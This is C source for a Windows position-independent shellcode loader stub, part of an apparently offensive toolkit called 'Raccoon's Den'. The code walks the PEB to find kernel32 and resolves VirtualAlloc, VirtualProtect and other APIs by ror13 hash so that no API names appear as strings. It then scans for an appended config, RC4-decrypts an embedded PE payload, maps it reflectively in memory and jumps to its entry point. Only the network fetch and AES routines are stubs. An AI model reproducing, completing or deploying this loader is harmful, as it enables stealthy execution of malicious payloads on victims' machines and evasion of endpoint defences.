/*
 * stub.c — Mode-3 PIC shellcode stub (Raccoon's Den, BLUEPRINT_V5 TEIL 1).
 *
 * See stub.h and README.md for the honesty contract. Short version:
 *   IMPLEMENTED + HOST-TESTED (./build.sh test; RFC 6229 RC4 vectors + a
 *   synthetic PE):
 *     rc4_apply, payload_decode (the loaderpack wire format), exec_payload_impl
 *     (PE32+ in-memory map: headers, sections, DIR64 relocations, imports by
 *     name, RX flip).
 *   IMPLEMENTED + RUNTIME-VERIFIED on Windows (x64 emulation):
 *     peb_base, find_module, find_export, the hashers, sc_memcpy/sc_memset.
 *   COMPILE-VERIFIED ONLY (Windows syscall layer, not run on Windows):
 *     exec_payload (the kernel32 hash-resolved wrapper and the final jump),
 *     find_config, stub_entry.
 *   NOT IMPLEMENTED (fail closed, do not fake success):
 *     fetch_https (WinHTTP), aes256_gcm_open (argon2id+AES-GCM) — see stub.h.
 *
 * Position-independence notes (why this file avoids the CRT and, crucially, the
 * .rdata section):
 *   - No libc: freestanding build, our own mem helpers.
 *   - No string literals anywhere: a literal lands in .rodata, and the flat .bin
 *     is extracted with `objcopy --only-section=.text`, so any .rodata reference
 *     becomes a dangling pointer in the payload. The API names are therefore
 *     reduced to their ror13 hashes at author time (the RD_H_* constants in
 *     stub.h) instead of being hashed from a literal at runtime — the standard
 *     PIC technique.
 *   - No COMPILER-emitted section references either: "no literals" is necessary
 *     but not sufficient. clang silently vectorized rc4_apply's S-box init
 *     (S[i]=i) into a 32-byte .rdata constant table — a dangling pointer in the
 *     flat .bin despite there being no literal in the source. build.sh compiles
 *     with -fno-vectorize -fno-slp-vectorize AND checks the COFF for any .text
 *     relocation whose target is another section, failing the build if one
 *     appears (it caught exactly this).
 *   - All state comes from the patched stub_config_t located by find_config.
 */
#include "stub.h"

/* ------------------------------------------------------------------ */
/* Freestanding helpers                                               */
/* ------------------------------------------------------------------ */

/* ------------------------------------------------------------------ */
/* Freestanding helpers                                               */
/* ------------------------------------------------------------------ */

void *sc_memcpy(void *dst, const void *src, u64 n) {
    u8 *d = (u8 *)dst;
    const u8 *s = (const u8 *)src;
    for (u64 i = 0; i < n; i++) d[i] = s[i];
    return dst;
}

void *sc_memset(void *dst, int c, u64 n) {
    u8 *d = (u8 *)dst;
    for (u64 i = 0; i < n; i++) d[i] = (u8)c;
    return dst;
}

/* ror13 additive hash over a NUL-terminated, case-sensitive ASCII string (export
 * names). Portable — it has no Windows dependency — so the host test can re-derive
 * the RD_H_* constants in stub.h against this implementation. hash_mod_wide below
 * is the same function over the PEB's UTF-16, uppercased. */
u32 ror13(const char *s) {
    u32 h = 0;
    while (*s) {
        h = (h >> 13) | (h << 19);      /* ror 13 */
        h += (u8)*s++;
    }
    return h;
}

/* Unaligned-safe readers/writers: PE structures are not guaranteed 8-byte
 * aligned at every offset we touch (relocation and IAT entries in particular).
 * Going through sc_memcpy avoids strict-aliasing and alignment faults. */
static u16 rd_u16(const u8 *p) { u16 v; sc_memcpy(&v, p, 2); return v; }
static u32 rd_u32(const u8 *p) { u32 v; sc_memcpy(&v, p, 4); return v; }
static u64 rd_u64(const u8 *p) { u64 v; sc_memcpy(&v, p, 8); return v; }
static void wr_u64(u8 *p, u64 v) { sc_memcpy(p, &v, 8); }

/* ------------------------------------------------------------------ */
/* RC4 (loaderpack wire-format decode)                                */
/* ------------------------------------------------------------------ */

/* Standard RC4: key-scheduling then PRGA XOR. RC4 is its own inverse, so this
 * both encrypts and decrypts; it matches pkg/loaderpack.rc4Crypt (the same KSA +
 * PRGA the Nim loader uses) byte-for-byte, which RFC 6229 vectors confirm. */
int rc4_apply(const u8 *key, u32 key_len, u8 *data, u64 len) {
    if (!key || key_len == 0 || key_len > 256) return -1;
    u8 s[256];
    for (u32 i = 0; i < 256; i++) s[i] = (u8)i;
    u32 j = 0;
    for (u32 i = 0; i < 256; i++) {
        j = (j + s[i] + key[i % key_len]) & 0xFF;
        u8 t = s[i]; s[i] = s[j]; s[j] = t;
    }
    u32 a = 0, b = 0;
    for (u64 n = 0; n < len; n++) {
        a = (a + 1) & 0xFF;
        b = (b + s[a]) & 0xFF;
        u8 t = s[a]; s[a] = s[b]; s[b] = t;
        data[n] ^= s[(s[a] + s[b]) & 0xFF];
    }
    return 0;
}

int payload_decode(u8 *framed, u64 framed_len, const u8 *key, u32 key_len,
                   u8 **out_pe, u64 *out_len) {
    if (!framed || framed_len < 4) return -1;
    u32 n = ((u32)framed[0] << 24) | ((u32)framed[1] << 16) |
            ((u32)framed[2] << 8) | (u32)framed[3];
    if ((u64)n > framed_len - 4) return -1;   /* header longer than the buffer */
    u8 *pe = framed + 4;
    if (rc4_apply(key, key_len, pe, n) != 0) return -1;
    if (out_pe) *out_pe = pe;
    if (out_len) *out_len = n;
    return 0;
}

/* ------------------------------------------------------------------ */
/* PE32+ in-memory mapper (pure; syscalls arrive as callbacks)        */
/* ------------------------------------------------------------------ */

#define IMAGE_DIR_IMPORT    1
#define IMAGE_DIR_BASERELOC 5
#define IMAGE_REL_BASED_DIR64 10
#define IMAGE_ORDINAL_FLAG64  0x8000000000000000ULL
#define MEM_COMMIT_RESERVE    0x3000u
#define PAGE_READWRITE        0x04u
#define PAGE_EXECUTE_READ     0x20u

/*
 * apply_relocs walks the .reloc directory and adds delta to every DIR64 entry.
 * ABSOLUTE (type 0) entries are padding and are skipped. The loop is bounded by
 * min(directory size, bytes left in the image) so a malformed directory cannot
 * walk off the mapped buffer.
 */
static void apply_relocs(u8 *base, const u8 *dirs, u32 size_of_image, u64 delta) {
    u32 rva = rd_u32(dirs + IMAGE_DIR_BASERELOC * 8);
    u32 size = rd_u32(dirs + IMAGE_DIR_BASERELOC * 8 + 4);
    if (!rva || !size || rva >= size_of_image) return;
    u64 n = size;
    if (n > (u64)size_of_image - rva) n = (u64)size_of_image - rva;
    u64 off = 0;
    while (off + 8 <= n) {
        const u8 *blk = base + rva + off;
        u32 page = rd_u32(blk);
        u32 bsize = rd_u32(blk + 4);
        if (bsize < 8 || off + bsize > n) break;   /* malformed block → stop */
        u32 count = (bsize - 8) / 2;
        for (u32 i = 0; i < count; i++) {
            u16 e = rd_u16(blk + 8 + (u64)i * 2);
            if ((u16)(e >> 12) != IMAGE_REL_BASED_DIR64) continue; /* ABSOLUTE/pad */
            u64 target = (u64)page + (u64)(e & 0x0FFF);
            if (target + 8 <= (u64)size_of_image) {
                u64 v = rd_u64(base + target);
                wr_u64(base + target, v + delta);
            }
        }
        off += bsize;
    }
}

/* resolve_imports walks the import directory and patches each IAT thunk with the
 * resolved address. Name imports only; an ordinal import resolves to NULL and is
 * left for the caller to notice. */
static void resolve_imports(u8 *base, const u8 *dirs, u32 size_of_image,
                            rd_loadlib_fn loadlib, rd_getproc_fn getproc) {
    u32 rva = rd_u32(dirs + IMAGE_DIR_IMPORT * 8);
    if (!rva || rva >= size_of_image || !loadlib || !getproc) return;
    u64 off = 0;
    while (rva + off + 20 <= (u64)size_of_image) {
        const u8 *d = base + rva + off;
        u32 ilt = rd_u32(d + 0);   /* OriginalFirstThunk */
        u32 name = rd_u32(d + 12);
        u32 iat = rd_u32(d + 16);  /* FirstThunk */
        if (!ilt && !name && !iat) break; /* null descriptor terminates */
        u64 thunk_rva = ilt ? ilt : iat;
        if (name && name < size_of_image && iat && iat < size_of_image &&
            thunk_rva < size_of_image) {
            void *mod = loadlib((const char *)(base + name));
            if (mod) {
                for (u64 k = 0; thunk_rva + k * 8 + 8 <= (u64)size_of_image &&
                                iat + k * 8 + 8 <= (u64)size_of_image; k++) {
                    u64 thunk = rd_u64(base + thunk_rva + k * 8);
                    if (!thunk) break;
                    void *fn = NULLPTR;
                    if (!(thunk & IMAGE_ORDINAL_FLAG64)) {
                        u32 hn = (u32)thunk;
                        if ((u64)hn + 2 < (u64)size_of_image)
                            fn = getproc(mod, (const char *)(base + hn + 2));
                    }
                    wr_u64(base + iat + k * 8, (u64)(void *)fn);
                }
            }
        }
        off += 20;
    }
}

u8 *exec_payload_impl(const u8 *image, u64 len,
                      rd_alloc_fn alloc, rd_protect_fn protect,
                      rd_loadlib_fn loadlib, rd_getproc_fn getproc) {
    if (!image || !alloc || len < 0x40) return NULLPTR;
    if (image[0] != 'M' || image[1] != 'Z') return NULLPTR;

    u32 e_lfanew = rd_u32(image + 0x3C);
    if ((u64)e_lfanew + 4 + 20 > len) return NULLPTR;
    const u8 *nt = image + e_lfanew;
    if (nt[0] != 'P' || nt[1] != 'E' || nt[2] != 0 || nt[3] != 0) return NULLPTR;

    const u8 *fh = nt + 4;                 /* IMAGE_FILE_HEADER */
    u16 nsec = rd_u16(fh + 2);
    u16 optsz = rd_u16(fh + 16);
    const u8 *oh = fh + 20;                /* IMAGE_OPTIONAL_HEADER64 */
    if ((u64)(oh - image) + 112 > len) return NULLPTR;   /* need through the data dirs */
    if (rd_u16(oh + 0) != 0x20B) return NULLPTR;         /* PE32+ only */
    u32 entry_rva = rd_u32(oh + 16);
    u64 image_base = rd_u64(oh + 24);
    u32 size_of_image = rd_u32(oh + 56);
    u32 size_of_headers = rd_u32(oh + 60);
    u32 num_dirs = rd_u32(oh + 108);
    if (size_of_image == 0 || size_of_headers == 0) return NULLPTR;
    if ((u64)size_of_headers > len) size_of_headers = (u32)len;
    const u8 *dirs = oh + 112;

    u8 *base = (u8 *)alloc(NULLPTR, size_of_image, MEM_COMMIT_RESERVE, 0x04 /*RW*/);
    if (!base) return NULLPTR;

    sc_memcpy(base, image, size_of_headers);

    /* Section headers sit right after the optional header. */
    const u8 *sec = oh + optsz;
    if ((u64)(sec - image) + (u64)nsec * 40 > len) nsec = 0;
    for (u32 i = 0; i < nsec; i++) {
        const u8 *s = sec + (u64)i * 40;
        u32 vs = rd_u32(s + 8);
        u32 va = rd_u32(s + 12);
        u32 raw = rd_u32(s + 16);
        u32 praw = rd_u32(s + 20);
        if (va == 0 || vs == 0 || va >= size_of_image) continue;
        u64 cp = raw < vs ? raw : vs;
        if (cp > (u64)size_of_image - va) cp = (u64)size_of_image - va;
        if (cp && (u64)praw + cp <= len) sc_memcpy(base + va, image + praw, cp);
    }

    u64 delta = (u64)(void *)base - image_base;
    if (delta && num_dirs > IMAGE_DIR_BASERELOC)
        apply_relocs(base, dirs, size_of_image, delta);
    if (num_dirs > IMAGE_DIR_IMPORT)
        resolve_imports(base, dirs, size_of_image, loadlib, getproc);

    if (protect) {
        u32 old = 0;
        protect(base, size_of_image, 0x20 /*PAGE_EXECUTE_READ*/, &old);
    }
    if (entry_rva == 0 || entry_rva >= size_of_image) return NULLPTR;
    return base + entry_rva;
}

/*
 * find_config_in locates the patched stub_config_t in [base, base+len). It
 * requires BOTH RD_CFG_MARKER and its bit-complement at offset 8: the bare 8-byte
 * marker is also a `movabs` immediate in the Windows find_config wrapper below, so
 * a lone-marker scan matches its own code. The complement adds a second immediate
 * a few instruction bytes away, never at exactly offset 8, so the pair cannot
 * occur in the code stream.
 *
 * It takes an explicit buffer so the acquisition layout is host-testable: the
 * patcher (cmd/stubpack) appends the config to the .text blob, and a host test can
 * call this on that exact buffer knowing nothing about where the code lives.
 */
const stub_config_t *find_config_in(const u8 *base, u64 len) {
    if (!base || len < sizeof(stub_config_t)) return NULLPTR;
    const u64 last = len - sizeof(stub_config_t);
    for (u64 i = 0; i <= last; i++) {
        const u8 *c = base + i;
        if (rd_u64(c) == RD_CFG_MARKER && rd_u64(c + 8) == RD_CFG_MARKER_XOR)
            return (const stub_config_t *)c;
    }
    return NULLPTR;
}

/* ------------------------------------------------------------------ */
/* Windows-only layer: PEB walk, config scan, syscall wrapper, entry  */
/* ------------------------------------------------------------------ */
#ifndef RD_HOST_TEST

static u8 to_upper(u8 c) { return (c >= 'a' && c <= 'z') ? (u8)(c - 0x20) : c; }

/* hash_mod_wide hashes a module basename (uppercased) from the PEB's UTF-16
 * LDR name so it produces the same value as hash_mod_ascii would on ASCII. */
static u32 hash_mod_wide(const u16 *s, u32 len_bytes) {
    u32 h = 0;
    u32 n = len_bytes / 2;
    for (u32 i = 0; i < n; i++) {
        h = (h >> 13) | (h << 19);
        h += to_upper((u8)(s[i] & 0xFF));
    }
    return h;
}

void *peb_base(void) {
    void *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
}

void *find_module(u32 name_hash) {
    void *peb = peb_base();
    if (!peb) return NULLPTR;
    u8 *ldr = *(u8 **)((u8 *)peb + 0x18);
    if (!ldr) return NULLPTR;
    u8 *head = ldr;                        /* &Ldr.InLoadOrderModuleList is 0x10 in */
    head += 0x10;
    u8 *cur = *(u8 **)head;
    while (cur && cur != head) {
        void *dll_base = *(void **)(cur + 0x18);
        u16 name_len = *(u16 *)(cur + 0x48);
        u16 *name_buf = *(u16 **)(cur + 0x50);
        if (dll_base && name_buf && hash_mod_wide(name_buf, name_len) == name_hash)
            return dll_base;
        cur = *(u8 **)cur;
    }
    return NULLPTR;
}

void *find_export(void *module_base, u32 name_hash) {
    if (!module_base) return NULLPTR;
    u8 *base = (u8 *)module_base;
    u32 e_lfanew = rd_u32(base + 0x3C);
    u8 *nt = base + e_lfanew;
    u32 exp_rva = rd_u32(nt + 4 + 20 + 112 + 0 * 8);       /* DataDirectory[0] */
    u32 exp_size = rd_u32(nt + 4 + 20 + 112 + 0 * 8 + 4);
    if (!exp_rva) return NULLPTR;
    u8 *exp = base + exp_rva;
    u32 num_names = rd_u32(exp + 24);
    u32 funcs_rva = rd_u32(exp + 28);
    u32 names_rva = rd_u32(exp + 32);
    u32 ords_rva = rd_u32(exp + 36);
    const u8 *names = base + names_rva;
    const u8 *ords = base + ords_rva;
    const u8 *funcs = base + funcs_rva;
    for (u32 i = 0; i < num_names; i++) {
        const char *nm = (const char *)(base + rd_u32(names + (u64)i * 4));
        if (ror13(nm) == name_hash) {
            u16 ord = rd_u16(ords + (u64)i * 2);
            u32 fn_rva = rd_u32(funcs + (u64)ord * 4);
            if (fn_rva >= exp_rva && fn_rva < exp_rva + exp_size)
                return NULLPTR;  /* forwarded export — caller must resolve */
            return base + fn_rva;
        }
    }
    return NULLPTR;
}

/*
 * find_config (Windows entry) scans FORWARD from this function's own address,
 * because in the injected blob the code and the appended config share one
 * contiguous allocation, and find_config sits inside the code. The real work is
 * find_config_in (portable, above); this only chooses the window and the origin.
 * The 1 MiB bound keeps a missing config from walking off the mapping.
 */
static const stub_config_t *find_config(void) {
    return find_config_in((const u8 *)(void *)&find_config, 1u << 20);
}

int fetch_https(const stub_config_t *cfg, const u8 *path, u8 *out, u64 out_cap, u64 *out_len) {
    (void)cfg; (void)path; (void)out; (void)out_cap; (void)out_len;
    /* NOT IMPLEMENTED. Resolve WINHTTP.DLL and issue a WINHTTP_FLAG_SECURE GET.
     * Kept as the named Mode-3 acquisition rest-gap; fails closed so the stub
     * cannot silently appear to have fetched anything. */
    return -1;
}

int aes256_gcm_open(const stub_config_t *cfg,
                    const u8 *payload_enc, u64 payload_len,
                    const u8 *key_enc, u64 key_len,
                    u8 *out, u64 *out_len) {
    (void)cfg; (void)payload_enc; (void)payload_len;
    (void)key_enc; (void)key_len; (void)out; (void)out_len;
    /* NOT IMPLEMENTED — the KDF is argon2id (see stub.h). The shipping decode
     * path is payload_decode (loaderpack RC4), which stub_entry uses. */
    return -1;
}

int exec_payload(const u8 *image, u64 len) {
    void *k32 = find_module(RD_H_KERNEL32_DLL);
    if (!k32) return -1;
    rd_alloc_fn alloc = (rd_alloc_fn)find_export(k32, RD_H_VIRTUALALLOC);
    rd_protect_fn protect = (rd_protect_fn)find_export(k32, RD_H_VIRTUALPROTECT);
    rd_loadlib_fn loadlib = (rd_loadlib_fn)find_export(k32, RD_H_LOADLIBRARYA);
    rd_getproc_fn getproc = (rd_getproc_fn)find_export(k32, RD_H_GETPROCADDR);
    if (!alloc || !protect || !loadlib || !getproc) return -1;
    u8 *entry = exec_payload_impl(image, len, alloc, protect, loadlib, getproc);
    if (!entry) return -1;
    ((void (*)(void))entry)();   /* takes over; the original thread never returns */
    return 0;
}

void stub_entry(void) {
    const stub_config_t *cfg = find_config();
    if (!cfg || cfg->rc4_key_len == 0 || cfg->rc4_key_len > RD_CFG_KEY_MAX) return;
    if (cfg->payload_len == 0) return;   /* nothing baked; acquisition is a rest-gap */

    /* The framed payload sits immediately after the config struct (see stub.h).
     * payload_decode is in-place, which mutates the embedded blob in the .bin —
     * acceptable (it is one-shot) and avoids a second buffer. */
    u8 *framed = (u8 *)(void *)cfg + sizeof(stub_config_t);
    u8 *pe = NULLPTR;
    u64 pe_len = 0;
    if (payload_decode(framed, cfg->payload_len, cfg->rc4_key, cfg->rc4_key_len,
                       &pe, &pe_len) != 0)
        return;
    (void)exec_payload(pe, pe_len);
    /* On success exec_payload does not return; otherwise fall through and exit. */
}

#endif /* !RD_HOST_TEST */
